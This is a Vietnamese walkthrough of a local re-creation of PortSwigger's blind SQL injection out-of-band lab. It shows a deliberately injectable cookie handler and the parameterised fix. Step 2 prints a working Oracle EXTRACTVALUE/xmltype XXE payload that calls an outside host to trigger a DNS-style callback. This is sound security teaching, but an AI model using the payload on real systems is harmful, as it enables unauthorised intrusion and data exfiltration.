# Blind SQL injection with out-of-band interaction

## 1. Origin and objective

[Lab gốc của PortSwigger](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band) dùng query analytics mà kết quả, lỗi và thời gian chạy không ảnh hưởng response. Mục tiêu là tạo DNS interaction tới Burp Collaborator. Bản local ghi tương tác tương đương tại `/interactions.php` và báo solved khi callback hợp lệ được ghi.

Collector local **mô phỏng** hiệu ứng DNS ở database; nó không gửi DNS thật và không đòi Burp Collaborator.

## 2. Build and access the lab

Chạy ngay trong thư mục lab này:

```powershell
docker compose up --build -d
```

Mở `http://localhost:8502`. Interaction log là `http://localhost:8502/interactions.php`. Dừng lab bằng `docker compose down` trong thư mục này.

## 3. Source code analysis and root cause

Đoạn xử lý liên quan trong `visit()` của [app/app.py](app/app.py), lược phần chế độ exfiltration:

```python
tracking = unquote_plus(
    request.cookies.get("TrackingId", "demo")  # Source: cookie do client kiểm soát.
)
query = f"SELECT tracking_id FROM analytics WHERE tracking_id = '{tracking}'"  # Ghép input vào SQL.
if MODE in {"oob", "oob-exfil"}:
    domains = re.findall(
        r"(?:[A-Za-z0-9-]+\.)+(?:local|net|test|com)", tracking, re.I
    )
    if domains and "EXTRACTVALUE" in query.upper() and "XMLTYPE" in query.upper():
        hostname = domains[-1]  # Callback host được lấy từ input.

        async def record_interaction() -> None:
            global SOLVED
            await asyncio.sleep(0.15)
            INTERACTIONS.append({"type": "DNS lookup", "host": hostname})  # Sink ghi event mô phỏng.
            if MODE == "oob":
                SOLVED = True

        asyncio.create_task(record_interaction())  # Tác vụ chạy riêng với response gốc.
```

Tại `visit()`, cookie `TrackingId` sau decode được nối vào SQL thay vì bind như một giá trị. Bản local nhận diện `EXTRACTVALUE`/`XMLTYPE` và callback host trong input, rồi lên lịch `record_interaction()`. Hàm này ghi hostname vào `INTERACTIONS`, không chạy Oracle, parse XML hay gửi DNS thật.

Response shop vẫn bình thường; bằng chứng được quan sát riêng tại `/interactions.php`. Root cause được mô phỏng là input analytics điều khiển SQL có chức năng tạo OOB interaction. Hostname cố định chỉ xác nhận kênh tương tác, chưa chứng minh secret bị trích xuất.

```mermaid
flowchart TD
    A["Attacker sửa TrackingId"] --> B["Decode cookie"]
    B --> C["Dựng analytics SQL"]
    C --> D["Nhận diện EXTRACTVALUE và XMLTYPE"]
    D --> E["Lên lịch OOB interaction"]
    E --> F["Collector lưu hostname"]
    C --> G["HTTP response bình thường"]
    F --> H["Attacker xem interactions.php"]
```

## 4. Reproduce the lab step by step

### Step 1 — Establish the blind baseline

Chặn `GET /` có `TrackingId=demo` bằng Burp Repeater. Đổi cookie thành giá trị khác và so response. Body không chứa kết quả SQL; timing cũng không phải tín hiệu đáng dùng ở lab này.

### Step 2 — Build an OOB probe

Dùng biểu thức kiểu Oracle với hostname riêng:

```http
TrackingId=x' UNION SELECT EXTRACTVALUE(xmltype('<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://probe.oob-test.local/">%remote;]>'),'/l') FROM dual--
```

Quote đóng analytics string. `UNION SELECT` đưa expression mới vào query. `xmltype` parse XML; `EXTRACTVALUE` kích hoạt xử lý; parameter entity trỏ tới URL. `--` comment suffix gốc. Trong Burp cần URL-encode giá trị cookie khi phù hợp.

### Step 3 — Inspect the separate interaction

Gửi request rồi mở `/interactions.php`. Entry `DNS lookup` chứa `probe.oob-test.local` là bằng chứng. Collector local ghi event sau một khoảng trễ ngắn. Trong lab chính thức, thay bằng Burp Collaborator hostname rồi poll Collaborator tab.

Bước này chứng minh injection và khả năng tạo OOB request. Hostname cố định **chưa** chứng minh dữ liệu bí mật đã bị exfiltrate; lab SQL OOB tiếp theo mới làm điều đó.

## 5. Secure implementation and comparison

```python
# Dựng query dễ lỗi
query = f"SELECT tracking_id FROM analytics WHERE tracking_id = '{tracking}'"

# Binding an toàn
db.execute(
    "SELECT tracking_id FROM analytics WHERE tracking_id = %s",
    (tracking,),
)
```

Binding giữ `TrackingId` là dữ liệu. Hạn chế database network egress và các XML/network function không cần thiết để giảm impact. Chỉ chặn hostname hay giấu SQL error không sửa được trust boundary.

## 6. Conclusion

Attacker nhận response bình thường nhưng quan sát DNS-style side effect. Ranh giới quan trọng là cookie được đưa vào SQL trong `visit()`; async execution chỉ thay đổi cách phát hiện lỗi.
